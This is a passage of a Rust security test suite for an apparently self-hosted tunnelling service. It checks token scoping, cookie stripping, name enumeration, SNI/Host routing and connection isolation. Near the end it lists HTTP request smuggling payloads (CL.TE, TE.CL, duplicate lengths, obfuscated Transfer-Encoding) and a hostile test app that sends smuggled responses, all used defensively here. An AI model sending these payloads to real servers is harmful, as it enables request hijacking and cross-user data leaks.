    assert_eq!((s, code(&v.to_string()).as_str()), (StatusCode::UNAUTHORIZED, "invalid_enrollment_token"), "{v}");

    // The agent gateway takes agent tokens only.
    let (_, v) = env.api_json("POST", "/api/v1/passes", Some(&cast.alice.api), json!({})).await;
    let pass = v["pass"].as_str().unwrap().to_string();
    for (what, token) in [("the admin token", &cast.admin), ("Alice's API token", &cast.alice.api), ("Alice's connect pass", &pass), ("Alice's session", &cast.alice.cookie)] {
        assert_eq!(HostileAgent::connect(&env, token, Hello::default()).await.err(), Some(StatusCode::UNAUTHORIZED), "{what}");
    }
    assert!(HostileAgent::connect(&env, first["agent_token"].as_str().unwrap(), Hello::default()).await.is_ok(), "the control: its own token");

    // An API token carries the role its user has now, and ends with the account.
    assert_eq!(env.api("GET", "/api/v1/audit", Some(&cast.root.api)).await.0, StatusCode::OK);
    let root = format!("/api/v1/users/{}", cast.root.id);
    env.api_json("PATCH", &root, Some(&cast.admin), json!({ "role": "member" })).await;
    assert_eq!(env.api("GET", "/api/v1/audit", Some(&cast.root.api)).await.0, StatusCode::FORBIDDEN, "a demoted administrator's token");
    assert_eq!(env.ui("/audit", Some(&cast.root.cookie), None).await.location.as_deref(), Some("/account"), "and his session");
    env.api_json("PATCH", &root, Some(&cast.admin), json!({ "disabled": true })).await;
    assert_eq!(env.api("GET", "/api/v1/me", Some(&cast.root.api)).await.0, StatusCode::UNAUTHORIZED, "a disabled account's token");

    // Alice's management session, sent to her private tunnel by hand (a browser never would: it's
    // a __Host- cookie), opens nothing. The control: her tunnel cookie does.
    let r = env.tunnel_get(&wiki_host, "/whoami", &cast.alice.cookie, false).await;
    assert_eq!((r.status, r.error.as_deref()), (StatusCode::UNAUTHORIZED, Some("unauthenticated")), "{}", r.body);
    let cookie = tunnel_cookie(&env, &wiki_host, &cast.alice.cookie).await.unwrap();
    assert!(env.tunnel_get(&wiki_host, "/whoami", &cookie, false).await.body.starts_with("alice user=alice@example.com"));
    assert!(env.tunnel_get(&site_host, "/", "", false).await.status.is_success());
}

/// ISO-I7, ISO-I5. A management session cookie that reaches a tunnel host (sent by a script or a
/// client that isn't a browser; browsers keep `__Host-` cookies to the management host) is taken
/// off before the request goes to the application, as the tunnel cookie is: an application never
/// holds a credential for the management host.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn the_management_session_never_reaches_an_application() {
    let env = server().await;
    let cast = Cast::new(&env).await;
    let app = CountingApp::start("alice").await;
    let wiki = cast.add(&env, &cast.laptop_a, &[&app.port.to_string(), "--name", "wiki", "--tag", TEAM_A]).await;
    let site = cast.add(&env, &cast.laptop_a, &[&app.port.to_string(), "--name", "site", "--public"]).await;
    let (wiki_host, site_host) = (hostname(wiki["public_url"].as_str().unwrap()), hostname(site["public_url"].as_str().unwrap()));
    let tunnel = tunnel_cookie(&env, &wiki_host, &cast.alice.cookie).await.unwrap();
    // The control: the tunnel cookie is taken off, the application's own cookie kept.
    let r = env.tunnel_get(&wiki_host, "/whoami", &format!("{tunnel}; theirs=1"), false).await;
    assert!(r.body.ends_with("cookie=theirs=1"), "{}", r.body);
    for (host, cookies) in [(&site_host, format!("{}; theirs=1", cast.alice.cookie)), (&wiki_host, format!("{tunnel}; {}; theirs=1", cast.alice.cookie))] {
        let r = env.tunnel_get(host, "/whoami", &cookies, false).await;
        assert_eq!(r.status, StatusCode::OK, "{host}");
        assert!(r.body.ends_with("cookie=theirs=1"), "{host}: the app saw MagicPipes' management session: {}", r.body);
    }
}

/// L01, EXC-06. Signed in, Mallory learns from the sign-in page only that a private web tunnel
/// exists at a hostname (403 against 404): not whose it is, its name or anything about it, for
/// tunnel names and custom hostnames alike. Signed out, Eve learns the same from the tunnel host
/// (a sign-in redirect against 404). The controls: Alice is let in.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_signed_in_member_learns_only_that_a_private_name_exists() {
    let env = server().await;
    let cast = Cast::new(&env).await;
    let app = CountingApp::start("alice").await;
    let echo = common::tcp_echo_app().await;
    let shop = format!("qshopz.app.{BASE}");
    env.api_json("POST", "/api/v1/hostnames", Some(&cast.admin), json!({ "hostname": shop, "owner_user_id": cast.alice.id })).await;
    let port = app.port.to_string();
    let wiki = cast.add(&env, &cast.laptop_a, &[&port, "--name", "qwikiz", "--tag", TEAM_A]).await;
    let store = cast.add(&env, &cast.laptop_a, &[&port, "--hostname", &shop]).await;
    let public = CountingApp::start("public").await;
    cast.add(&env, &cast.laptop_a, &[&public.port.to_string(), "--name", "qsitez", "--public"]).await;
    cast.add(&env, &cast.laptop_a, &[&echo.port.to_string(), "--tcp", "--name", "qdbz"]).await;
    let wiki_host = hostname(wiki["public_url"].as_str().unwrap());
    let state = "statestatestatestatestate";
    let ask = |host: String| {
        let (env, cookie) = (&env, cast.mallory.cookie.clone());
        async move { env.ui(&format!("/auth/tunnel?host={host}&state={state}&return=/"), Some(&cookie), None).await }
    };
    let secrets = [cast.alice.email.as_str(), "qwikiz", store["name"].as_str().unwrap(), cast.alice.personal_tag.as_str(), "laptop-a", &port, TEAM_A];
    let mut seen = Vec::new();
    for host in [wiki_host.clone(), shop.clone()] {
        let r = ask(host.clone()).await;
        assert_eq!(r.status, StatusCode::FORBIDDEN, "{host}: {}", r.html);
        // The page says the host she typed and who she is, nothing else about the tunnel.
        let page = r.html.replace(&host, "{HOST}");
        let told: Vec<&str> = secrets.iter().copied().filter(|s| page.contains(s)).collect();
        assert!(told.is_empty(), "{host}: the refusal tells {told:?}");
        seen.push(page);
    }
    assert_eq!(seen[0], seen[1], "a custom hostname's refusal differs from a tunnel name's");
    for host in [format!("nothing.{BASE}"), format!("qsitez.{BASE}"), format!("qdbz.{BASE}"), format!("nothing.app.{BASE}")] {
        assert_eq!(ask(host.clone()).await.status, StatusCode::NOT_FOUND, "{host}");
    }
    // Signed out, at the tunnel host itself.
    assert_eq!(env.tunnel_get(&wiki_host, "/", "", true).await.status, StatusCode::SEE_OTHER);
    assert_eq!(env.tunnel_get(&shop, "/", "", true).await.status, StatusCode::SEE_OTHER);
    // A name nobody has gets no certificate, so no answer at all (nor does any other unknown name).
    assert!(env.try_connect(&format!("nothing.{BASE}"), env.https_port).await.is_err());
    assert_eq!(app.hits(), 0);
    // The control.
    assert!(tunnel_cookie(&env, &shop, &cast.alice.cookie).await.is_ok());
}

/// S2, ISO-C1. Mallory can't publish a tunnel under a name that passes for the product's own
/// sign-in: `login`, `auth`, `signin`, `sso`, `account`. Names the product reserves today
/// (`admin`, `manage`, `magicpipes`, ...) are the control.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_member_cannot_publish_names_that_pass_for_the_product() {
    let env = server().await;
    let cast = Cast::new(&env).await;
    let mallory = HostileAgent::connect(&env, &cast.laptop_m.token, Hello::default()).await.unwrap();
    let public = |name: &str| Rpc::Register(RegisterTunnel { visibility: Some(Visibility::Public), ..hostile::http(name) });
    for name in ["admin", "manage", "magicpipes", "localhost"] {
        assert_eq!(outcome(&mallory.rpc(&public(name)).await), "invalid_name", "the control: {name}");
    }
    let mut taken = Vec::new();
    for name in ["login", "auth", "signin", "sign-in", "sso", "account", "accounts", "id", "oauth"] {
        let r = mallory.rpc(&public(name)).await;
        if outcome(&r) != "invalid_name" {
            taken.push(format!("{name}: {}", outcome(&r)));
        }
    }
    assert!(taken.is_empty(), "Mallory published {taken:?}");
}

/// Bytes back from `127.0.0.1:port` after sending `msg`, until it closes or goes quiet.
async fn tcp_round_trip(port: u16, msg: &[u8]) -> Vec<u8> {
    use tokio::io::{AsyncReadExt, AsyncWriteExt};
    let Ok(mut s) = tokio::net::TcpStream::connect(("127.0.0.1", port)).await else { return Vec::new() };
    if s.write_all(msg).await.is_err() {
        return Vec::new();
    }
    let mut got = vec![0u8; msg.len()];
    match tokio::time::timeout(std::time::Duration::from_secs(10), s.read_exact(&mut got)).await {
        Ok(Ok(_)) => got,
        _ => Vec::new(),
    }
}

/// EXC-01's edges. A public tunnel admits anyone who has its address, Eve included, but tells her
/// nothing else: the API lists nothing to her. A public port's allow-list still applies: a client
/// outside it is cut off before anything reaches the application. The control: one inside it gets
/// through.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_public_tunnel_admits_anyone_and_an_allow_list_still_applies() {
    let env = server().await;
    let cast = Cast::new(&env).await;
    let app = CountingApp::start("alice-site").await;
    let echo = common::tcp_echo_app().await;
    let site = cast.add(&env, &cast.laptop_a, &[&app.port.to_string(), "--name", "site", "--public"]).await;
    let (s, _, body) = env.get_public(&hostname(site["public_url"].as_str().unwrap()), "/").await;
    assert_eq!((s, body.as_str()), (StatusCode::OK, "alice-site"), "Eve reaches a public tunnel");
    for path in ["/api/v1/tunnels", "/api/v1/shared", "/api/v1/agents"] {
        assert_eq!(env.api("GET", path, None).await.0, StatusCode::UNAUTHORIZED, "{path}");
    }
    let echo_port = echo.port.to_string();
    let outside = cast.add(&env, &cast.laptop_a, &[&echo_port, "--tcp", "--name", "outside", "--allow-cidr", "10.0.0.0/8"]).await;
    let inside = cast.add(&env, &cast.laptop_a, &[&echo_port, "--tcp", "--name", "inside", "--allow-cidr", "127.0.0.1/32"]).await;
    let port = |v: &Value| v["public_port"].as_u64().unwrap_or_else(|| panic!("no public port: {v}")) as u16;
    assert_eq!(tcp_round_trip(port(&outside), b"hello").await, b"", "a client outside the allow-list got through");
    assert_eq!(tcp_round_trip(port(&inside), b"hello").await, b"hello", "the control: inside the allow-list");
}

/// ISO-C5, S5, P7 (the edge of the opt-in). Once a machine's owner turns replicas on, a second run
/// with the machine's token serves beside the first instead of replacing it: a thief's copy of the
/// token then takes a share of the traffic without closing anything. What still shows is the run
/// count on the machine, which says 2.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn with_replicas_on_another_run_serves_beside_and_shows_in_the_run_count() {
    let env = server().await;
    let cast = Cast::new(&env).await;
    let (first_app, thief_app) = (CountingApp::start("alice-run").await, CountingApp::start("thief-run").await);
    let first = HostileAgent::connect(&env, &cast.laptop_a.token, Hello::instance("aliceinstance0000000000a")).await.unwrap();
    let site = info(first.rpc(&Rpc::Register(RegisterTunnel { visibility: Some(Visibility::Public), ..hostile::http("site") })).await);
    first.serve(&site.id, first_app.port);
    first.cert_ready(&site.hostname).await;
    let (s, v) = env.api_json("PATCH", &format!("/api/v1/agents/{}", cast.laptop_a.id), Some(&cast.alice.api), json!({ "replicas": true })).await;
    assert_eq!(s, StatusCode::OK, "{v}");
    let thief = HostileAgent::connect(&env, &cast.laptop_a.token, Hello::instance("thiefthiefthiefthiefthie")).await.unwrap();
    thief.serve(&site.id, thief_app.port);
    // A replica takes its share once it registers the tunnel itself.
    assert_eq!(outcome(&thief.rpc(&Rpc::Register(RegisterTunnel { id: Some(site.id.clone()), ..hostile::http("site") })).await), "tunnel");
    env.eventually("the thief's run to get a request", std::time::Duration::from_secs(30), || async {
        env.get_public(&site.hostname, "/").await;
        thief_app.hits() > 0
    })
    .await;
    assert!(!first.is_closed(), "the first run stays");
    let a = agent_view(&env, &cast, &cast.laptop_a.id).await;
    assert_eq!((a["runs"].as_u64(), a["replicas"].as_bool()), (Some(2), Some(true)), "{a}");
}

// ---- T02: tunnel-to-tunnel isolation on the data plane (W2) --------------------------------------

/// An `evil-app` that answers every request with `<label> path=<path> user=<x-magicpipes-user>`.
fn labelled(label: &'static str) -> hostile::Handler {
    std::sync::Arc::new(move |s: &Seen| {
        let user = s.all("x-magicpipes-user").first().copied().unwrap_or_default().to_string();
        Reply::Bytes(respond(200, &[("Content-Type", "text/plain")], &format!("{label} path={} user={user}", s.path)))
    })
}

/// Writes `bytes` on a new TLS connection to 127.0.0.1:`port` with server name `sni` and reads
/// until the server closes it (bounded).
async fn raw(env: &Env, sni: &str, port: u16, bytes: &[u8]) -> String {
    use tokio::io::{AsyncReadExt, AsyncWriteExt};
    let Ok(mut tls) = env.try_connect(sni, port).await else { return "no TLS".into() };
    if tls.write_all(bytes).await.is_err() {
        return String::new();
    }
    let mut out = Vec::new();
    let _ = tokio::time::timeout(Duration::from_secs(30), tls.read_to_end(&mut out)).await;
    String::from_utf8_lossy(&out).into_owned()
}

/// Opens a TLS connection, writes `bytes` and reads a response head: the stream, kept open, and
/// the head.
async fn raw_head(env: &Env, sni: &str, port: u16, bytes: &[u8]) -> (tokio_rustls::client::TlsStream<tokio::net::TcpStream>, String) {
    use tokio::io::{AsyncReadExt, AsyncWriteExt};
    let mut tls = env.connect(sni, port).await;
    tls.write_all(bytes).await.unwrap();
    let mut head = Vec::new();
    let mut byte = [0u8; 1];
    while !head.ends_with(b"\r\n\r\n") && head.len() < 65536 {
        match tokio::time::timeout(Duration::from_secs(30), tls.read(&mut byte)).await {
            Ok(Ok(1)) => head.push(byte[0]),
            _ => break,
        }
    }
    (tls, String::from_utf8_lossy(&head).into_owned())
}

/// Whether an upgraded connection still carries bytes both ways: what's written comes back.
async fn still_open(tls: &mut tokio_rustls::client::TlsStream<tokio::net::TcpStream>) -> bool {
    use tokio::io::{AsyncReadExt, AsyncWriteExt};
    if tls.write_all(b"ping").await.is_err() {
        return false;
    }
    let mut got = [0u8; 4];
    matches!(tokio::time::timeout(Duration::from_secs(10), tls.read_exact(&mut got)).await, Ok(Ok(_)) if &got == b"ping")
}

/// Waits until an upgraded connection has been closed by the server.
async fn closes(tls: &mut tokio_rustls::client::TlsStream<tokio::net::TcpStream>) -> bool {
    let until = std::time::Instant::now() + Duration::from_secs(30);
    while std::time::Instant::now() < until {
        if !still_open(tls).await {
            return true;
        }
    }
    false
}

/// The status codes of the responses in `text`, in order (bodies here never say `HTTP/1.1`).
fn statuses(text: &str) -> Vec<u16> {
    text.match_indices("HTTP/1.1 ").filter_map(|(i, _)| text.get(i + 9..i + 12)?.parse().ok()).collect()
}

/// The value of every header `name` (any case) in a raw response.
fn header_values(text: &str, name: &str) -> Vec<String> {
    let head = text.split("\r\n\r\n").next().unwrap_or_default();
    head.lines().filter_map(|l| l.split_once(':')).filter(|(k, _)| k.trim().eq_ignore_ascii_case(name)).map(|(_, v)| v.trim().to_string()).collect()
}

/// A WebSocket handshake as a browser sends it, with `cookie`.
fn upgrade_request(host: &str, port: u16, path: &str, cookie: &str, extra: &str) -> String {
    let cookie = if cookie.is_empty() { String::new() } else { format!("Cookie: {cookie}\r\n") };
    format!(
        "GET {path} HTTP/1.1\r\nHost: {host}:{port}\r\nConnection: Upgrade\r\nUpgrade: websocket\r\nSec-WebSocket-Version: 13\r\n\
         Sec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==\r\n{cookie}{extra}\r\n"
    )
}

/// `evil-app` answering `/ws` with a protocol switch and echoing what follows, and anything else
/// as [`labelled`] does.
fn with_upgrades(label: &'static str) -> hostile::Handler {
    let plain = labelled(label);
    std::sync::Arc::new(move |s: &Seen| {
        if s.path.starts_with("/ws") {
            Reply::Echo(b"HTTP/1.1 101 Switching Protocols\r\nConnection: Upgrade\r\nUpgrade: websocket\r\nSec-WebSocket-Accept: s3pPLMBiTxaQ9kYGzzhZRbK+xOo=\r\n\r\n".to_vec())
        } else {
            plain(s)
        }
    })
}

/// ISO-R1, ISO-R7, P1, P3, P6. A request reaches the tunnel its TLS server name and its `Host` both
/// name, and nothing else: every pair across Alice's public `site`, her custom hostname, Bob's
/// `blog` and the management host, on separate ports and with the management host on the tunnels'
/// port. A name that disagrees gets 421 and reaches no application; so do a request pipelined
/// behind a good one, an absolute-form URI naming another host, and `CONNECT`. A connection
/// without a server name gets no certificate. The controls: each name reaches its own app, in
/// upper case and with a trailing dot too.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_request_reaches_only_the_tunnel_its_tls_name_and_host_agree_on() {
    for one_port in [false, true] {
        let env = if one_port { Env::sharing_one_port(Tls::DevCa).await } else { server().await };
        let cast = Cast::new(&env).await;
        let (a, b, c) = (EvilApp::start(labelled("alice-site")).await, EvilApp::start(labelled("bob-blog")).await, EvilApp::start(labelled("alice-shop")).await);
        let shop = format!("qshop.app.{BASE}");
        let (s, v) = env.api_json("POST", "/api/v1/hostnames", Some(&cast.admin), json!({ "hostname": shop, "owner_user_id": cast.alice.id })).await;
        assert!(s.is_success(), "{v}");
        let site = hostname(cast.add(&env, &cast.laptop_a, &[&a.port.to_string(), "--name", "site", "--public"]).await["public_url"].as_str().unwrap());
        let blog = hostname(cast.add(&env, &cast.laptop_b, &[&b.port.to_string(), "--name", "blog", "--public"]).await["public_url"].as_str().unwrap());
        cast.add(&env, &cast.laptop_a, &[&c.port.to_string(), "--hostname", &shop, "--public"]).await;
        let mgmt = env.mgmt_host.clone();
        let names = [site.clone(), blog.clone(), shop.clone(), mgmt.clone()];
        let apps = [(&site, &a, "alice-site"), (&blog, &b, "bob-blog"), (&shop, &c, "alice-shop")];
        let mut wrong = Vec::new();
        let mut n = 0;
        for sni in &names {
            let port = if *sni == mgmt { env.mgmt_port } else { env.https_port };
            let same = |h: &str| h.trim_end_matches('.').eq_ignore_ascii_case(sni);
            let hosts: Vec<String> = names.iter().cloned().chain([sni.to_ascii_uppercase(), format!("{sni}.")]).collect();
            for host in hosts {
                n += 1;
                let text = raw(&env, sni, port, format!("GET /r{n} HTTP/1.1\r\nHost: {host}:{port}\r\nConnection: close\r\n\r\n").as_bytes()).await;
                let status = statuses(&text).first().copied().unwrap_or(0);
                let app = apps.iter().find(|(h, ..)| *h == sni);
                let ok = match (same(&host), app) {
                    (true, Some((_, _, label))) => status == 200 && text.contains(&format!("{label} path=/r{n} ")),
                    // The management host's own answer (a page, or "not found").
                    (true, None) => status != 421 && !text.contains(" path=/r"),
                    (false, _) => status == 421,
                };
                if !ok {
                    wrong.push(format!("SNI {sni}, Host {host}: {}", text.lines().next().unwrap_or("nothing")));
                }
            }
        }
        // Every request an app saw had its own name as SNI and Host.
        for (h, app, label) in &apps {
            // The agent's readiness probe at `/` aside.
            let mine: Vec<String> = app.paths().into_iter().filter(|p| p != "/").collect();
            let expected = 3; // the name as it is, upper case, trailing dot
            if mine.len() != expected {
                wrong.push(format!("{label} ({h}) saw {mine:?}"));
            }
        }
        // A name the listener doesn't serve gets no answer on the management port.
        if !one_port {
            for name in [&site, &blog, &shop] {
                if env.try_connect(name, env.mgmt_port).await.is_ok() {
                    wrong.push(format!("the management port completed a handshake for {name}"));
                }
            }
        }
        // Pipelined behind a good request, an absolute-form URI, CONNECT.
        let p = env.https_port;
        let text = raw(&env, &site, p, format!("GET /first HTTP/1.1\r\nHost: {site}\r\n\r\nGET /second HTTP/1.1\r\nHost: {blog}\r\nConnection: close\r\n\r\n").as_bytes()).await;
        if statuses(&text) != [200, 421] {
            wrong.push(format!("pipelined: {:?}", statuses(&text)));
        }
        let text = raw(&env, &site, p, format!("GET https://{blog}/abs HTTP/1.1\r\nHost: {site}\r\nConnection: close\r\n\r\n").as_bytes()).await;
        if statuses(&text).first() == Some(&200) {
            wrong.push(format!("absolute form naming another host: {}", text.lines().next().unwrap_or_default()));
        }
        let text = raw(&env, &site, p, format!("GET https://{blog}/abs HTTP/1.1\r\nHost: {blog}\r\nConnection: close\r\n\r\n").as_bytes()).await;
        if statuses(&text).first() != Some(&421) {
            wrong.push(format!("absolute form and Host both naming another host: {}", text.lines().next().unwrap_or_default()));
        }
        let text = raw(&env, &site, p, format!("CONNECT {blog}:443 HTTP/1.1\r\nHost: {blog}:443\r\nConnection: close\r\n\r\n").as_bytes()).await;
        if statuses(&text).first() != Some(&405) {
            wrong.push(format!("CONNECT: {}", text.lines().next().unwrap_or_default()));
        }
        // No server name at all: no certificate.
        let mut config = (*env.tls()).clone();
        config.enable_sni = false;
        let tcp = tokio::net::TcpStream::connect(("127.0.0.1", p)).await.unwrap();
        let name = rustls_pki_types::ServerName::try_from(site.clone()).unwrap();
        if tokio_rustls::TlsConnector::from(std::sync::Arc::new(config)).connect(name, tcp).await.is_ok() {
            wrong.push("a handshake without a server name succeeded".into());
        }
        let asked = |app: &EvilApp| app.paths().into_iter().filter(|p| p != "/").collect::<Vec<_>>();
        assert!(asked(&b).len() == 3 && asked(&a).iter().filter(|p| p.starts_with("/first")).count() == 1, "{:?} {:?}", a.paths(), b.paths());
        assert!(wrong.is_empty(), "one port: {one_port}\n{}", wrong.join("\n"));
    }
}

/// ISO-R2, P1, P7. Two tunnels on one machine each get only their own requests, though the server
/// keeps connections to them open and reuses them; after a tunnel's settings change (a new
/// version), and after the machine connects again, no request goes over a connection opened before.
/// laptop-a is a stand-in agent here, so each connection it was given stays wired to the app it was
/// opened for: a reused old connection would show as an answer from the old app. The control:
/// connections are reused (fewer connections than requests).
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn pooled_connections_carry_only_their_own_tunnels_requests() {
    let env = server().await;
    let cast = Cast::new(&env).await;
    let (one, two, three, four) =
        (EvilApp::start(labelled("one")).await, EvilApp::start(labelled("two")).await, EvilApp::start(labelled("three")).await, EvilApp::start(labelled("four")).await);
    let public = |name: &str, target: &str| RegisterTunnel { visibility: Some(Visibility::Public), target: target.into(), ..hostile::http(name) };
    let first = HostileAgent::connect(&env, &cast.laptop_a.token, Hello::instance("aliceinstance0000000000a")).await.unwrap();
    let t1 = info(first.rpc(&Rpc::Register(public("one", "http://127.0.0.1:1"))).await);
    let t2 = info(first.rpc(&Rpc::Register(public("two", "http://127.0.0.1:2"))).await);
    first.serve(&t1.id, one.port);
    first.serve(&t2.id, two.port);
    // Their certificates are issued after the registration answers (LR-16, LR-36).
    first.cert_ready(&t1.hostname).await;
    first.cert_ready(&t2.hostname).await;
    let check =|label: &'static str, host: String, i: usize| {
        let env = &env;
        async move {
            let (s, _, body) = env.get_public(&host, &format!("/{i}")).await;
            (s == StatusCode::OK && body == format!("{label} path=/{i} user=")).then_some(()).ok_or(format!("{host} /{i}: {s} {body}"))
        }
    };
    let mut wrong = Vec::new();
    for i in 0..40 {
        let r = if i % 2 == 0 { check("one", t1.hostname.clone(), i).await } else { check("two", t2.hostname.clone(), i).await };
        wrong.extend(r.err());
    }
    // At once, in both directions.
    let both: Vec<_> = (40..80).map(|i| if i % 2 == 0 { check("one", t1.hostname.clone(), i) } else { check("two", t2.hostname.clone(), i) }).collect();
    wrong.extend(futures_util::future::join_all(both).await.into_iter().filter_map(Result::err));
    assert!(wrong.is_empty(), "{wrong:?}");
    assert!(one.connections() < 20 && two.connections() < 20, "the control: connections are reused ({} and {})", one.connections(), two.connections());

    // `one` changes its settings; new connections for it go to `three`. Nothing goes to `one` again.
    first.serve(&t1.id, three.port);
    let changed = info(first.rpc(&Rpc::Register(RegisterTunnel { id: Some(t1.id.clone()), ..public("one", "http://127.0.0.1:3") })).await);
    assert_eq!(changed.id, t1.id);
    let before = one.seen().len();
    for i in 100..120 {
        wrong.extend(check("three", t1.hostname.clone(), i).await.err());
    }
    assert_eq!(one.seen().len(), before, "a request to `one` went over a connection from before its change");
    // The machine connects again (a new run); nothing goes over the old run's connections.
    let second = HostileAgent::connect(&env, &cast.laptop_a.token, Hello::instance("aliceinstance0000000000b")).await.unwrap();
    second.serve(&t1.id, four.port);
    second.serve(&t2.id, four.port);
    for t in [&t1, &t2] {
        assert_eq!(outcome(&second.rpc(&Rpc::Register(RegisterTunnel { id: Some(t.id.clone()), ..public(&t.name, "http://127.0.0.1:4") })).await), "tunnel");
    }
    let (b1, b2, b3) = (one.seen().len(), two.seen().len(), three.seen().len());
    for i in 200..220 {
        let r = if i % 2 == 0 { check("four", t1.hostname.clone(), i).await } else { check("four", t2.hostname.clone(), i).await };
        wrong.extend(r.err());
    }
    assert_eq!((one.seen().len(), two.seen().len(), three.seen().len()), (b1, b2, b3), "a request went over the old run's connections");
    assert!(wrong.is_empty(), "{wrong:?}");
}

/// ISO-R3, L12, P1, P3. On connections the server shares between visitors of a tunnel, one
/// visitor's request or response never lands in another's. Client A sends the classic
/// disagreements about where a message ends (`Content-Length` with `Transfer-Encoding`, two
/// lengths, odd `Transfer-Encoding`s, a folded header, bare LF, an oversized head, `Expect`), and
/// `evil-app` answers some requests twice, short, or with a body where none belongs. After each,
/// client B's requests get B's own answers, and no request A hid in a body reaches the app unless A
/// got its answer. A reads until the server closes its connection, which it does to one left idle
/// after `header_read_timeout_secs`: 3 s here, not the 30 s default, which four of the attacks
/// waited out.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn one_visitors_message_never_lands_in_anothers() {
    let env = Env::with_public_settings(Tls::DevCa, "trusted_proxies = [\"127.0.0.1/32\"]", "header_read_timeout_secs = 3", "").await;
    let cast = Cast::new(&env).await;
    let app = EvilApp::start(std::sync::Arc::new(|s: &Seen| {
        let ok = |body: &str| respond(200, &[], body);
        let at = format!("path={}", s.path);
        match s.path.as_str() {
            "/twice" => Reply::Bytes([ok(&at), ok("SMUGGLED-SECOND-ANSWER")].concat()),
            "/short" => Reply::Close(b"HTTP/1.1 200 OK\r\nContent-Length: 100\r\n\r\nonly ten b".to_vec()),
            "/no-content" => Reply::Bytes(b"HTTP/1.1 204 No Content\r\nContent-Length: 22\r\n\r\nSMUGGLED-SECOND-ANSWER".to_vec()),
            "/not-modified" => Reply::Bytes(b"HTTP/1.1 304 Not Modified\r\nContent-Length: 22\r\n\r\nSMUGGLED-SECOND-ANSWER".to_vec()),
            "/head" => Reply::Bytes(b"HTTP/1.1 200 OK\r\nContent-Length: 22\r\n\r\nSMUGGLED-SECOND-ANSWER".to_vec()),
            "/continue" => Reply::Bytes([b"HTTP/1.1 100 Continue\r\n\r\n".to_vec(), ok(&at)].concat()),
            "/no-upgrade" => Reply::Bytes([ok(&at), ok("SMUGGLED-SECOND-ANSWER")].concat()),
            "/chunked-extra" => Reply::Bytes(b"HTTP/1.1 200 OK\r\nTransfer-Encoding: chunked\r\nContent-Length: 3\r\n\r\n4\r\nabcd\r\n0\r\n\r\nSMUGGLED-SECOND-ANSWER".to_vec()),
            _ => Reply::Bytes(ok(&at)),
        }
    }))
    .await;
    let site = hostname(cast.add(&env, &cast.laptop_a, &[&app.port.to_string(), "--name", "site", "--public"]).await["public_url"].as_str().unwrap());
    let h = format!("{site}:{}", env.https_port);
    let hidden = format!("GET /smuggled HTTP/1.1\r\nHost: {h}\r\n\r\n");
    let attacks: Vec<(&str, String)> = vec![
        ("CL.TE", format!("POST / HTTP/1.1\r\nHost: {h}\r\nContent-Length: 4\r\nTransfer-Encoding: chunked\r\n\r\n0\r\n\r\n{hidden}")),
        ("TE.CL", format!("POST / HTTP/1.1\r\nHost: {h}\r\nTransfer-Encoding: chunked\r\nContent-Length: {}\r\n\r\n0\r\n\r\n{hidden}", 5 + hidden.len())),
        ("two lengths", format!("POST / HTTP/1.1\r\nHost: {h}\r\nContent-Length: 0\r\nContent-Length: {}\r\n\r\n{hidden}", hidden.len())),
        ("two different lengths in one", format!("POST / HTTP/1.1\r\nHost: {h}\r\nContent-Length: 0, {}\r\n\r\n{hidden}", hidden.len())),
        ("a signed length", format!("POST / HTTP/1.1\r\nHost: {h}\r\nContent-Length: +{}\r\n\r\n{hidden}", hidden.len())),
        ("TE xchunked", format!("POST / HTTP/1.1\r\nHost: {h}\r\nTransfer-Encoding: xchunked\r\nContent-Length: 4\r\n\r\n0\r\n\r\n{hidden}")),
        ("TE chunked, identity", format!("POST / HTTP/1.1\r\nHost: {h}\r\nTransfer-Encoding: chunked, identity\r\n\r\n0\r\n\r\n{hidden}")),
        ("TE identity, chunked", format!("POST / HTTP/1.1\r\nHost: {h}\r\nTransfer-Encoding: identity, chunked\r\nContent-Length: 4\r\n\r\n0\r\n\r\n{hidden}")),
        ("TE with a space before the colon", format!("POST / HTTP/1.1\r\nHost: {h}\r\nTransfer-Encoding : chunked\r\nContent-Length: 4\r\n\r\n0\r\n\r\n{hidden}")),
        ("TE with a tab", format!("POST / HTTP/1.1\r\nHost: {h}\r\nTransfer-Encoding:\tchunked\r\nContent-Length: 4\r\n\r\n0\r\n\r\n{hidden}")),
        ("TE folded", format!("POST / HTTP/1.1\r\nHost: {h}\r\nTransfer-Encoding:\r\n chunked\r\nContent-Length: 4\r\n\r\n0\r\n\r\n{hidden}")),
        ("two TEs", format!("POST / HTTP/1.1\r\nHost: {h}\r\nTransfer-Encoding: chunked\r\nTransfer-Encoding: identity\r\nContent-Length: 4\r\n\r\n0\r\n\r\n{hidden}")),
        ("bare LF", format!("POST / HTTP/1.1\nHost: {h}\nContent-Length: 0\n\n{}", hidden.replace("\r\n", "\n"))),
        ("chunk size overflow", format!("POST / HTTP/1.1\r\nHost: {h}\r\nTransfer-Encoding: chunked\r\n\r\nffffffffffffffff1\r\nA\r\n0\r\n\r\n{hidden}")),
        ("chunk with a bare LF", format!("POST / HTTP/1.1\r\nHost: {h}\r\nTransfer-Encoding: chunked\r\n\r\n3\nabc\r\n0\r\n\r\n{hidden}")),
        ("an oversized head", format!("GET / HTTP/1.1\r\nHost: {h}\r\nX-Big: {}\r\n\r\n{hidden}", "a".repeat(200_000))),
        ("Expect without a body", format!("POST / HTTP/1.1\r\nHost: {h}\r\nExpect: 100-continue\r\nContent-Length: {}\r\n\r\n{hidden}", hidden.len())),
        ("HTTP/1.0 keep-alive", format!("POST / HTTP/1.0\r\nHost: {h}\r\nConnection: keep-alive\r\nContent-Length: {}\r\n\r\n{hidden}", hidden.len())),
        ("the app answers twice", format!("GET /twice HTTP/1.1\r\nHost: {h}\r\nConnection: close\r\n\r\n")),
        ("the app answers short", format!("GET /short HTTP/1.1\r\nHost: {h}\r\nConnection: close\r\n\r\n")),
        ("a body on 204", format!("GET /no-content HTTP/1.1\r\nHost: {h}\r\nConnection: close\r\n\r\n")),
        ("a body on 304", format!("GET /not-modified HTTP/1.1\r\nHost: {h}\r\nConnection: close\r\n\r\n")),
